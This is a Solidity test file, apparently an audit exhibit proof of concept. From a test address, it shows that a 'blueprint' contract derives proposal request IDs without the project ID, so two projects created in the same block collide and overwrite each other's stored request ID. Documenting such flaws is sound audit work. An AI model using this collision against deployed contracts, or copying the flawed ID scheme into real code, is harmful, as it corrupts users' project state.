// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L00b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        bytes32 pid1 = keccak256("collision-project-1");
        bytes32 pid2 = keccak256("collision-project-2");

        vm.startPrank(attacker);

        // Two distinct projects, same block.timestamp, same user, same base64RecParam.
        // proposalRequest's requestID omits projectId, so both hash to the same ID.
        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(pid1, "recParam", "url");
        bytes32 req2 = blueprint.createProjectIDAndProposalRequest(pid2, "recParam", "url");

        vm.stopPrank();

        assertEq(req1, req2, "proposal request IDs did not collide");

        // Both projects now point at the same requestID and latestProposalRequestID is overwritten.
        (, bytes32 stored1,) = blueprint.getProjectInfo(pid1);
        (, bytes32 stored2,) = blueprint.getProjectInfo(pid2);
        assertEq(stored1, req1, "project1 requestProposalID mismatch");
        assertEq(stored2, req1, "project2 requestProposalID mismatch");
        assertEq(blueprint.getLatestProposalRequestID(attacker), req1, "latest request overwritten");
    }
}

